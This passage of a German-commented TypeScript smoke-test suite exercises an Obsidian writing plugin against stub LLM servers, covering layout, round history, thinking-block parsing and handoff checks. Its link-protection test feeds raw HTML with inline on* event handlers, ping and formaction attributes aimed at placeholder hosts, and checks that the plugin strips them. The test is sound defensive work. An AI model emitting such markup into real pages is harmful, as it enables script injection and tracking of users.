    record(NAMEN[1]!, hatApple, `Optionen: ${JSON.stringify(optionen.o ?? [])}`);

    // S3 — Wahl wie ein Nutzer: Dropdown setzen, change ausloesen
    await stelle.cdp.evaluate(`
      return ${stelle.el(`(() => {
        const sel = [...root.querySelectorAll("select")].find((s) => [...s.options].some((o) => (o.textContent || "").includes(${q(APPLE_LABEL)})));
        if (!sel) return { ok: false };
        const opt = [...sel.options].find((o) => (o.textContent || "").includes(${q(APPLE_LABEL)}));
        sel.value = opt.value;
        sel.dispatchEvent(new Event("change", { bubbles: true }));
        return { ok: true };
      })()`)};
    `);
    const gewaehlt = await pollUntil<{ transport: string | null }>(cdp, `
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      const src = await p.llm.resolve();
      return src.transport === "shortcuts" ? { transport: "shortcuts" } : null;
    `, 8000, 250);
    const hinweis = await stelleText(stelle);
    record(NAMEN[2]!, gewaehlt !== null, gewaehlt !== null
      ? `Quelle traegt transport shortcuts; Hinweis zur Grenze im Tab: ${/4096/.test(hinweis) ? "da" : "FEHLT"}`
      : "Quelle blieb HTTP — die Dropdown-Wahl kam nicht an");
    await closeSettings(cdp, stelle);
    stelle = null;

    // S4/S5 — ein Lauf. `window.open`-Stub VOR dem Klick, Rueckbau im finally.
    await cdp.evaluate(`
      window.__smokeOpenUrls = [];
      window.__smokeOrigOpen = window.open;
      window.open = (u) => { window.__smokeOpenUrls.push(String(u)); return null; };
      return { ok: true };
    `);
    stubGesetzt = true;
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    const url = await pollUntil<{ u: string }>(cdp, `const u = window.__smokeOpenUrls[0]; return u ? { u } : null;`, 10_000, 250);
    const dekodiert = url ? decodeURIComponent(url.u) : "";
    const istKurzbefehl = url !== null && url.u.startsWith("shortcuts://") && dekodiert.includes(APPLE_SHORTCUT);
    // Der gefaltete Prompt ist System- plus Nutzertext: deutlich mehr als der Kurzbefehl-Name.
    record(NAMEN[3]!, istKurzbefehl && dekodiert.length > url!.u.indexOf("?") + APPLE_SHORTCUT.length + 40,
      url ? `${url.u.slice(0, 60)}… (${url.u.length} Zeichen), Name ${dekodiert.includes(APPLE_SHORTCUT) ? "da" : "fehlt"}` : "window.open wurde nicht aufgerufen");

    const ende = await pollUntil<{ ok: boolean }>(cdp, `const s = document.querySelector(".okit-prompt-panel-status"); return s && (s.classList.contains("is-ok") || s.classList.contains("is-error")) ? { ok: true } : null;`, 30_000, 500);
    const meldung = (await text(cdp, ".okit-prompt-panel-status .okit-status-label")) ?? "";
    const istFehler = ende !== null && (await hasClass(cdp, ".okit-prompt-panel-status", "is-error"));
    record(NAMEN[4]!, istFehler && /Apple[ -]Intelligence/.test(meldung) && !/\(\d{3}\)/.test(meldung),
      `Status ${istFehler ? "is-error" : "nicht is-error"}, Meldung: ${JSON.stringify(meldung)}`);
  } catch (e) {
    for (const n of NAMEN) {
      if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
    }
  } finally {
    if (stelle) await closeSettings(cdp, stelle);
    if (stubGesetzt) {
      await cdp.evaluate(`window.open = window.__smokeOrigOpen; delete window.__smokeOrigOpen; delete window.__smokeOpenUrls; return { ok: true };`).catch(() => null);
    }
    await removeFakeManager(cdp).catch(() => null);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      if (!p) return { ok: false };
      p.settings.choice = {};
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `).catch(() => null);
    if (fake) await fake.close().catch(() => undefined);
  }
}

/** R1 — die Zeile der aktiven Runde laeuft in der Standardbreite der Sidebar nicht ueber (Welle 9).
 *
 *  Gemessen wird an einem ECHTEN Lauf gegen einen Fake-Server (zwei Runden, die zweite mit langer
 *  Anmerkung), bei ~300 px Sidebar-Breite: kein `.okit-vlist-row` darf breiter scrollen, als es
 *  ist. Anlass: `rounds.png` fuer die README zeigte den Fehler nur, wenn man ihn ansah — die Zeile
 *  wurde links abgeschnitten, und die Aufnahme haette ihn mit einer breiteren Sidebar versteckt.
 *  Gegenprobe: mit der alten Regel (`white-space: nowrap` vom Button) ist dieser Punkt rot. */
async function pruefeRundenZeile(cdp: Cdp): Promise<void> {
  const name = "R1 Runden-Zeile laeuft bei ~300 px nicht ueber";
  let fake: FakeChatEndpoint | null = null;
  let vorher: { eps: unknown; breite: number } | null = null;
  try {
    fake = await startFakeChatEndpoint("smoke-rounds-model");
    vorher = await cdp.evaluate<{ eps: unknown; breite: number }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints, breite: app.workspace.rightSplit.size ?? 300 };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(fake.url)}, model: "smoke-rounds-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      app.workspace.rightSplit.setSize(300);
      return { ok: true };
    `);
    // Quelle Textfeld, damit kein Editor gebraucht wird; Text tippen, damit die Quelle bereit ist.
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep the offer of another day.");
    const ok1 = await laufeTune(cdp);
    await setzeNotiz(cdp, "Keep the offer of another day, and mention the deadline once more.");
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    const ok2 = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelectorAll(".okit-vlist-row").length >= 2 && document.querySelector(".okit-prompt-panel-status")?.classList.contains("is-ok") ? { ok: true } : null;`, 30_000, 300);
    if (!ok1 || ok2 === null) { nichtGemessen(name, "zwei Runden liessen sich nicht herstellen (Fake-Lauf nicht gruen)"); return; }
    await new Promise((r) => setTimeout(r, 400));
    const m = await cdp.evaluate<{ zeilen: Array<{ scroll: number; client: number; panel: number }> }>(`
      const p = document.querySelector(".lt-panel");
      return { zeilen: [...document.querySelectorAll(".okit-vlist-row")].map((r) => ({ scroll: r.scrollWidth, client: r.clientWidth, panel: p ? p.clientWidth : 0 })) };
    `);
    const zu = m.zeilen.filter((z) => z.scroll > z.client + 1);
    record(name, m.zeilen.length >= 2 && zu.length === 0,
      zu.length === 0 ? `${m.zeilen.length} Zeilen, scrollWidth <= clientWidth (Panel ${m.zeilen[0]?.panel} px)` : `${zu.length} von ${m.zeilen.length} Zeilen laufen ueber: ${zu.map((z) => `${z.scroll} > ${z.client}`).join(", ")}`);
  } catch (e) {
    nichtGemessen(name, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(vorher.eps)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        app.workspace.rightSplit.setSize(${Number(vorher.breite)});
        return { ok: true };
      `).catch(() => null);
    }
    await waehleQuelle(cdp, 1).catch(() => "");
    if (fake) await fake.close().catch(() => undefined);
  }
}

/** R2/R3 — Rückwahl und schmales Panel, an einem echten Lauf gegen den Stub (Restliste der 0.1.x-Nachlese).
 *  R2: Nach zwei Runden waehlt ein Klick auf die erste Zeile der Verlaufsliste die Runde 1 zurueck: die Zeile ist aktiv
 *  (`is-active`, `aria-pressed`) und die Vorschau zeigt wieder DEREN Ergebnis (der Stub nummeriert die Antworten).
 *  R3: Bei ~230 px Sidebar-Breite (unter den 250 px der Restliste) ragt kein Bedienelement ueber den Rand des Panels, und das
 *  Panel scrollt nicht seitwaerts. Die tatsaechliche Breite steht im Detail: Obsidian kann die Sidebar nach unten begrenzen. */
async function pruefeRueckwahl(cdp: Cdp): Promise<void> {
  const R2 = "R2 Rueckwahl: Klick auf die vorletzte Runde zeigt deren Ergebnis, die Zeile ist aktiv";
  const R3 = "R3 Panel ragt bei ~230 px Sidebar-Breite nicht ueber den Rand";
  let stub: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let vorher: { eps: unknown; breite: number } | null = null;
  try {
    stub = await startLlmStub({ models: ["rw-model"], standard: { text: "Antwort-0", model: "rw-model" }, antwort: (_a, n) => ({ text: `Antwort-${n}`, model: "rw-model" }) });
    vorher = await cdp.evaluate<{ eps: unknown; breite: number }>(`return { eps: app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints, breite: app.workspace.rightSplit.size ?? 300 };`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: "rw-model" }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      app.workspace.rightSplit.setSize(300);
      return { ok: true };
    `);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep the offer of another day.");
    const ok1 = await laufeTune(cdp);
    await setzeNotiz(cdp, "Keep it short.");
    await clickReal(cdp, `document.querySelector(".okit-prompt-panel-send")`);
    const zwei = await pollUntil<{ ok: boolean }>(cdp, `return document.querySelectorAll(".okit-vlist-row").length >= 2 && document.querySelector(".okit-prompt-panel-status")?.classList.contains("is-ok") ? { ok: true } : null;`, 30_000, 300);
    if (!ok1 || zwei === null) { nichtGemessen(R2, "zwei Runden liessen sich nicht herstellen"); nichtGemessen(R3, "zwei Runden liessen sich nicht herstellen"); return; }
    const zweite = (await text(cdp, ".lt-result")) ?? "";
    // Die Sitzung traegt Runden frueherer Abschnitte: zurueckgewaehlt wird die vorletzte, also MEINE erste Runde.
    const anzahl = (await cdp.evaluate<{ n: number }>(`return { n: document.querySelectorAll(".okit-vlist-row").length };`)).n;
    const ziel = anzahl - 2;
    await clickReal(cdp, `document.querySelectorAll(".okit-vlist-row")[${ziel}]`);
    const zurueck = await pollUntil<{ vorschau: string }>(cdp, `const r = document.querySelectorAll(".okit-vlist-row")[${ziel}]; const v = document.querySelector(".lt-result"); return r && r.classList.contains("is-active") && v ? { vorschau: v.textContent.trim() } : null;`, 8000, 250);
    const m = await cdp.evaluate<{ pressed: string[]; vorschau: string }>(`return { pressed: [...document.querySelectorAll(".okit-vlist-row")].map((r) => r.getAttribute("aria-pressed")), vorschau: (document.querySelector(".lt-result") || { textContent: "" }).textContent.trim() };`);
    const nurZiel = m.pressed.every((x, i) => (x === "true") === (i === ziel));
    record(R2, zurueck !== null && nurZiel && m.vorschau !== zweite && m.vorschau.includes("Antwort-1") && zweite.includes("Antwort-2"),
      `${anzahl} Runden, Runde ${ziel + 1} zurueckgewaehlt; letzte Runde zeigte ${JSON.stringify(zweite.slice(0, 20))}, nach dem Klick ${JSON.stringify(m.vorschau.slice(0, 20))}, nur Zeile ${ziel + 1} aktiv: ${nurZiel}`);

    await cdp.evaluate(`app.workspace.rightSplit.setSize(230); return { ok: true };`);
    await new Promise((r) => setTimeout(r, 800));
    const b = await cdp.evaluate<{ panel: number; scroll: number; rand: number; raus: string[] }>(`
      const p = document.querySelector(".lt-panel");
      const pr = p.getBoundingClientRect();
      const raus = [...p.querySelectorAll("button, select, textarea, input")]
        .filter((e) => { const r = e.getBoundingClientRect(); return r.width > 0 && (r.right > pr.right + 1 || r.left < pr.left - 1); })
        .map((e) => (e.className || e.tagName) + " " + Math.round(e.getBoundingClientRect().right - pr.right));
      return { panel: Math.round(pr.width), scroll: p.scrollWidth - p.clientWidth, rand: Math.round(pr.right), raus };
    `);
    record(R3, b.panel > 0 && b.panel < 250 + 40 && b.scroll <= 1 && b.raus.length === 0,
      `Panel ${b.panel} px breit, seitwaerts scrollbar um ${b.scroll} px, ueberragende Elemente: ${b.raus.length === 0 ? "keine" : b.raus.join(", ")}`);
  } catch (e) {
    for (const n of [R2, R3]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(vorher.eps)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        app.workspace.rightSplit.setSize(${Number(vorher.breite)});
        return { ok: true };
      `).catch(() => null);
    }
    await waehleQuelle(cdp, 1).catch(() => "");
    if (stub) await stub.stop();
  }
}

/** T1/T1b — das Gemma-Format (Gemma-Abschluss, Welle 23): gemma-4 auf LM Studio ignoriert „none“ und schreibt sein Denken OHNE
 *  Oeffner in den Inhalt, beendet es mit `<channel|>` (gemessen 2026-10-14). Der Stub spielt das nach.
 *  T1: das Ergebnis ist nur die Antwort. T1b: das Denken landet im ausklappbaren Denkblock statt im Antworttext. Mit dem Stand vor
 *  Kit 0.60.3 (think-splitter ohne Kanalformat, ohne `onContentReset`) ist T1 rot — die Gegenprobe, die nach der Hebung nicht mehr messbar ist. */
async function pruefeGemma(cdp: Cdp): Promise<void> {
  const T1 = "T1 Gemma-Stub: das Denken ohne Oeffner steht nicht im Ergebnis";
  const T1b = "T1b Gemma-Stub: das Denken steht im ausklappbaren Denkblock";
  const MODELL = "google/gemma-4-e4b";
  const DENKEN = "The user wants me to make the mail more polite.\nI will keep the offer of another day.";
  let stub: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let vorher: unknown = null;
  try {
    stub = await startLlmStub({ models: [MODELL], takt: 150, standard: { text: "x", model: MODELL }, antwort: () => ({ text: `${DENKEN}<channel|>Sauberer Text`, laenge: 14, model: MODELL }) });
    vorher = await cdp.evaluate<unknown>(`return app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints;`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(MODELL)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep the offer of another day.");
    let imBlock = false;
    const ok = await laufeTune(cdp, async () => {
      const b = await pollUntil<{ ok: boolean }>(cdp, `const pre = document.querySelector(".okit-stream-reasoning pre"); return pre && pre.textContent.includes("The user wants") ? { ok: true } : null;`, 15_000, 100);
      imBlock = b !== null;
    });
    // Das Ergebnis steht seit dem Kit-Rahmen in der Vorschau (`.lt-result`), der Denkblock im Antwortbereich darueber; gemessen wird die Antwort.
    const vorschau = (await cdp.evaluate<string>(`const v = document.querySelector(".lt-result"); return v ? (v.textContent || "").trim() : "";`)).trim();
    const nachLauf = (await cdp.evaluate<{ n: number }>(`const pre = document.querySelector(".okit-stream-reasoning pre"); return { n: pre && pre.textContent.includes("The user wants") ? 1 : 0 };`)).n > 0;
    if (!ok && vorschau === "") { nichtGemessen(T1, "der Lauf wurde nicht gruen"); nichtGemessen(T1b, "der Lauf wurde nicht gruen"); return; }
    await haltePanelBild(cdp, "gemma-denkblock");
    record(T1, vorschau === "Sauberer Text", `Vorschau ${JSON.stringify(vorschau.slice(0, 90))}`);
    record(T1b, imBlock || nachLauf, `Denktext im Denkblock waehrend des Streams: ${imBlock}, nach dem Lauf: ${nachLauf}`);
  } catch (e) {
    for (const n of [T1, T1b]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await waehleQuelle(cdp, 1).catch(() => "");
    if (stub) await stub.stop();
  }
}

/** Die Runden verwerfen wie ein Nutzer (Knopf, dann Rueckfrage bestaetigen). Ohne Runden geschieht nichts. Die Rueckfrage oeffnet im aktiven Dokument (nach Abschnitt G nicht immer
 *  das Hauptfenster, siehe P2): gesucht in beiden, ein schon vorher offener Dialog zaehlt nicht. Liefert die Zahl der Runden danach und was geschah (Detailtext). */
async function verwerfeRunden(cdp: Cdp): Promise<{ runden: number; ist: string }> {
  const zahl = async (): Promise<number> => (await cdp.evaluate<{ n: number }>(`return { n: ${SITZUNG}.rounds.rounds.length };`)).n;
  const vorher = await zahl();
  if (vorher === 0) return { runden: 0, ist: "keine Runde" };
  if ((await count(cdp, ".okit-prompt-panel-discard")) === 0) return { runden: vorher, ist: "kein Knopf „Discard“" };
  await cdp.evaluate(`${DOKS} window.__ltAlteDialoge = new Set(docs.flatMap((d) => [...d.querySelectorAll(".modal-container .modal")])); return { ok: true };`);
  await clickReal(cdp, `document.querySelector(".okit-prompt-panel-discard")`);
  const frage = await pollUntil<{ haupt: boolean }>(cdp, `${DOKS}
    for (const d of docs) for (const m of d.querySelectorAll(".modal-container .modal")) {
      if (window.__ltAlteDialoge.has(m)) continue;
      const b = [...m.querySelectorAll(".modal-button-container button")].find((x) => /^(Discard|Verwerfen)$/.test(x.textContent.trim()));
      if (b) { b.click(); return { haupt: d === document }; }
    }
    return null;`, 5000, 200);
  await pollUntil<{ ok: boolean }>(cdp, `return ${SITZUNG}.rounds.rounds.length === 0 ? { ok: true } : null;`, 5000, 200);
  await cdp.evaluate(`delete window.__ltAlteDialoge; return { ok: true };`);
  return { runden: await zahl(), ist: frage === null ? "keine Rueckfrage gefunden" : `Rueckfrage bestaetigt (${frage.haupt ? "Hauptfenster" : "aktives Fenster"})` };
}

async function pruefeKoda(cdp: Cdp): Promise<void> {
  const [K1, K2, K3, K4] = ["KH1 ohne Koda kein Knopf In Koda weiterreden", "KH2 mit Fake-Koda nach der ersten Runde sichtbar", "KH3 Klick uebergibt das Gespraech an Koda, gesendet wird nichts", "KH4 nach Verwerfen verschwindet der Knopf"] as const;
  const MODELL = "koda-stub-modell";
  const EINGABE = "Could you maybe send the report by Friday?";
  const AUSGABE = "Please send the report by Friday.";
  let stub: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let vorher: unknown = null;
  console.log("\nKH · In Koda weiterreden (Fake-Koda)");
  try {
    stub = await startLlmStub({ models: [MODELL], antwort: () => ({ text: AUSGABE, model: MODELL }) });
    const anfragen = (): number => stub!.anfragen().filter((a) => a.route === "chat").length;
    vorher = await cdp.evaluate<unknown>(`return app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints;`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(MODELL)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      app.commands.executeCommandById(${q(`${PLUGIN_ID}:open-panel`)});
      return { ok: true };
    `);
    await pollUntil<{ ok: boolean }>(cdp, `return document.querySelector(".lt-panel") ? { ok: true } : null;`, 10_000, 300);
    const runde = async (): Promise<boolean> => {
      await verwerfeRunden(cdp);
      await waehleQuelle(cdp, 2);
      await cdp.evaluate(`
        const el = document.querySelector(".lt-freetext");
        el.value = ${q(EINGABE)};
        el.dispatchEvent(new Event("input", { bubbles: true }));
        return { ok: true };
      `);
      return laufeTune(cdp);
    };

    await versteckeKoda(cdp);
    const okOhne = await runde();
    const ohne = await leseKodaKnopf(cdp);
    record(K1, okOhne && ohne.da === 1 && ohne.sichtbar === 0, `Lauf gruen ${okOhne}, Knoepfe im DOM ${ohne.da}, sichtbar ${ohne.sichtbar}`);

    await installFakeKoda(cdp);
    const ok = await runde();
    const mit = await leseKodaKnopf(cdp);
    record(K2, ok && mit.sichtbar === 1, `Lauf gruen ${ok}, sichtbar ${mit.sichtbar} (im DOM ${mit.da})`);

    const davor = anfragen();
    const aufrufe = await klickeKodaKnopf(cdp);
    const a = aufrufe[0];
    record(K3, aufrufe.length === 1 && a?.from === "LingoTuner" && a.text.includes(EINGABE) && a.text.includes(AUSGABE) && anfragen() === davor,
      `${aufrufe.length} Aufruf(e), von „${a?.from ?? ""}“, Text „${(a?.text ?? "").slice(0, 160)}“, neue Anfragen am Stub ${anfragen() - davor}`);

    const verworfen = await verwerfeRunden(cdp);
    const weg = await leseKodaKnopf(cdp);
    record(K4, mit.sichtbar === 1 && verworfen.runden === 0 && weg.sichtbar === 0, `vorher sichtbar ${mit.sichtbar}, danach ${weg.sichtbar} (im DOM ${weg.da}); ${verworfen.ist}, Runden danach ${verworfen.runden}`);
  } catch (e) {
    for (const n of [K1, K2, K3, K4]) if (!aufgezeichnet(n)) nichtGemessen(n, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    await entferneFakeKoda(cdp).catch(() => null);
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await waehleQuelle(cdp, 1).catch(() => "");
    if (stub) await stub.stop();
  }
}

/** L1 — Linkschutz am echten Eingangsweg. Bis Welle 36 setzte der Punkt HTML per `innerHTML` in den Antwortbereich, den ein Beobachter (`createStableWriter`, `domGuard`) im Strom ueberwachte.
 *  Seit dem Kit-Rahmen (Welle 37) ist der Strom reiner Text (`setText`) und Markdown entsteht erst in der Vorschau nach dem Lauf (`neutralizeModelMarkdown`, dann `renderMarkdownGuarded`, dessen
 *  Waechter nur waehrend des Renderns haengt): den Beobachter im Strom gibt es nicht mehr. Gemessen wird deshalb, was ein Modell tatsaechlich erreichen kann: der Stub antwortet mit dem rohen HTML,
 *  gezaehlt wird im laufenden Strom (Rumpf des Antwortbereichs) und nach dem Lauf in der Vorschau (`.lt-result`). Gegenprobe: dasselbe HTML per `innerHTML` ausserhalb behaelt alle Marker, sonst
 *  haette der Punkt nie rot werden koennen. Den Waechter selbst (Kappen waehrend des Renderns) pruefen die Tests des Kits (`dom-guard`). */
async function pruefeLinkschutz(cdp: Cdp): Promise<void> {
  const L1 = "LS1 Linkschutz: rohes HTML mit on*, ping, formaction, form, commandfor, popovertarget und label-for als Modellantwort wird weder im laufenden Strom noch in der Vorschau zu Elementen mit diesen Markern, sein Text bleibt lesbar; Gegenprobe: dasselbe HTML per innerHTML behaelt alle Marker";
  const MODELL = "link-modell";
  const MARKER = "__ltOnMarker";
  const HTML = [
    `<a href="https://example.org/ok" onclick="window.${MARKER} = 1" ping="https://example.invalid/ping">h-ok</a>`,
    `<p onmouseover="window.${MARKER} = 2">h-p</p>`,
    '<form action="https://example.invalid/form"><button formaction="https://example.invalid/fa">h-form</button></form>',
    '<button form="kf" commandfor="kd" popovertarget="kd" command="show-modal" popovertargetaction="show">h-ref</button><label for="kc">h-label</label>',
  ].join("");
  type Zahl = { anker: { h: string | null; attrs: string[] } | null; forms: number; formaction: number; on: number; ping: number; seite: number };
  const ZAEHLE = `
    const zaehle = (root) => {
      const all = Array.from(root.querySelectorAll("*"));
      const anker = all.find((e) => e.localName === "a" && e.textContent === "h-ok");
      const mit = (...n) => all.filter((e) => n.some((x) => e.hasAttribute(x))).length;
      return {
        anker: anker ? { h: anker.getAttribute("href"), attrs: anker.getAttributeNames().filter((n) => n.startsWith("on") || n === "ping") } : null,
        forms: all.filter((e) => e.localName === "form").length,
        formaction: mit("formaction"),
        on: all.filter((e) => e.getAttributeNames().some((n) => n.startsWith("on"))).length,
        ping: mit("ping"),
        seite: all.reduce((n, e) => n + ["form", "commandfor", "command", "popovertarget", "popovertargetaction"].filter((x) => e.hasAttribute(x)).length + (e.localName === "label" && e.hasAttribute("for") ? 1 : 0), 0),
      };
    };`;
  let stub: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let vorher: unknown = null;
  try {
    // Langsamer Strom in vier Stuecken: gezaehlt wird, solange er laeuft, und danach in der Vorschau.
    const stuecke = HTML.match(/.{1,60}/g) ?? [HTML];
    stub = await startLlmStub({ models: [MODELL], takt: 400, standard: { text: "x", model: MODELL }, antwort: () => ({ stuecke, model: MODELL }) });
    vorher = await cdp.evaluate<unknown>(`return app.plugins.plugins[${q(PLUGIN_ID)}].settings.endpoints;`);
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      p.settings.endpoints = [{ url: ${q(stub.url)}, model: ${q(MODELL)} }];
      await p.saveSettings();
      p.llm.invalidate();
      await p.llm.resolve();
      return { ok: true };
    `);
    await waehleQuelle(cdp, 2);
    await cdp.evaluate(`
      const el = document.querySelector(".lt-freetext");
      el.value = "Could you maybe send the report by Friday?";
      el.dispatchEvent(new Event("input", { bubbles: true }));
      return { ok: true };
    `);
    await setzeNotiz(cdp, "Keep the offer of another day.");
    await cdp.evaluate(`delete window.${MARKER}; return { ok: true };`);
    let imStrom: { strom: Zahl; text: number } | null = null;
    const ok = await laufeTune(cdp, async () => {
      imStrom = await pollUntil<{ strom: Zahl; text: number }>(cdp, `
        const body = document.querySelector(".okit-prompt-panel-stream .okit-stream-body");
        if (!body || !document.querySelector(".okit-prompt-panel-status.is-checking") || !body.textContent.includes("h-form")) return null;
        ${ZAEHLE}
        return { strom: zaehle(body), text: body.textContent.length };`, 20_000, 100);
    });
    const nach = await cdp.evaluate<{ vorschau: Zahl | null; text: string; gegen: Zahl; marker: string }>(`
      ${ZAEHLE}
      const v = document.querySelector(".lt-result");
      const aussen = document.body.createDiv();
      aussen.innerHTML = ${q(HTML)};
      const gegen = zaehle(aussen);
      aussen.remove();
      return { vorschau: v ? zaehle(v) : null, text: v ? v.textContent : "", gegen, marker: String(window.${MARKER}) };`);
    const s0 = imStrom as { strom: Zahl; text: number } | null;
    if (!ok || nach.vorschau === null) { nichtGemessen(L1, `der Lauf mit der HTML-Antwort wurde nicht gruen oder zeigte keine Vorschau (Status ${(await text(cdp, ".okit-prompt-panel-status")) ?? "?"})`); return; }
    if (s0 === null) { nichtGemessen(L1, "das HTML stand nie im laufenden Strom (nach 20 s): der Strom-Teil ist ungemessen"); return; }
    const g = nach.gegen;
    const gegenText = `form ${g.forms}, formaction ${g.formaction}, on* ${g.on}, ping ${g.ping}, Seitenbezug-Attribute ${g.seite}, Anker-Attribute [${g.anker?.attrs.join(",")}]`;
    if (!(g.forms >= 1 && g.formaction >= 1 && g.on >= 2 && g.ping >= 1 && g.seite >= 6 && g.anker !== null && g.anker.attrs.length >= 2)) {
      nichtGemessen(L1, `die Gegenprobe ausserhalb behielt nicht alle Marker (${gegenText}): „sauber“ waere ohne sie nichts wert`);
      return;
    }
    const sauber = (z: Zahl): boolean => z.forms === 0 && z.formaction === 0 && z.on === 0 && z.ping === 0 && z.seite === 0 && (z.anker === null || z.anker.attrs.length === 0);
    const zeige = (z: Zahl): string => `form ${z.forms} · formaction ${z.formaction} · on* ${z.on} · ping ${z.ping} · Seitenbezug ${z.seite} · Anker ${z.anker ? `[${z.anker.attrs.join(",")}]` : "keiner"}`;
    const lesbar = ["h-ok", "h-p", "h-form", "h-ref", "h-label"].every((w) => nach.text.includes(w));
    record(L1, sauber(s0.strom) && sauber(nach.vorschau) && lesbar && nach.marker === "undefined",
      `im Strom (${s0.text} Zeichen, lief): ${zeige(s0.strom)} · Vorschau: ${zeige(nach.vorschau)}, Text ${lesbar ? "lesbar" : "UNVOLLSTAENDIG"} · Marker ${nach.marker} (verlangt: undefined) · Gegenprobe ausserhalb: ${gegenText} (alle verlangt: Marker da)`);
  } catch (e) {
    if (!aufgezeichnet(L1)) nichtGemessen(L1, `Messung abgebrochen: ${(e as Error).message}`);
  } finally {
    if (vorher !== null) {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${q(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(vorher)};
        await p.saveSettings();
        p.llm.invalidate();
        await p.llm.resolve();
        return { ok: true };
      `).catch(() => null);
    }
    await waehleQuelle(cdp, 1).catch(() => "");
    if (stub) await stub.stop();
  }
}

/** CL1–CL3 — Claude (Anthropic API) ueber den LLM Endpoint Manager, Pilot Welle 23 (Kit 0.62.0, Opt-in `transports.anthropic`).
 *  Gegenstelle: der zentrale LLM-Stub im Anthropic-Modus (Messages-API, geprueft: `x-api-key`, `anthropic-version`, Pflichtfelder). Kein
 *  Aufruf an api.anthropic.com. Der Fake-Manager (Bruecke) kennt `transport: "anthropic"` noch nicht im Typ; sein `list()` filtert
 *  aber schon nach `transports` und liefert den Eintrag nur, wenn der Aufrufer es verlangt (Kontrolle in CL1). */
async function pruefeClaude(cdp: Cdp, port: number): Promise<void> {
  const [CL1, CL2, CL3] = [
    "CL1 Fake-Manager mit Anbieter anthropic: der Endpunkt kommt nur mit Opt-in, das Plugin waehlt ihn",
    "CL2 Lauf gegen den Claude-Stub: Messages-API mit Schluessel, Ergebnis im Panel, Denken im Denkblock",
    "CL3 Fehler mitten im Strom: das Panel zeigt is-error mit der Meldung der API, das Teilergebnis bleibt",
  ];
  const MODELL = "claude-haiku-5-5";
  const SCHLUESSEL = "sk-ant-smoke-lingotuner";
  let stub: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let manager = false;
  let denkenAn = false;
  try {
    stub = await startLlmStub({
      anbieter: "anthropic",
      schluessel: SCHLUESSEL,
      models: [{ id: MODELL, capabilities: { effort: { supported: true }, thinking: { types: { adaptive: { supported: true } } } } }],
      takt: 120,
      standard: { reasoning: "Ich pruefe zuerst, welche Anmerkung gilt. ", text: "Claude-Antwort in zwei Absaetzen.\n\nZweiter Absatz.", laenge: 12, model: MODELL },
    });
    await removeFakeManager(cdp);
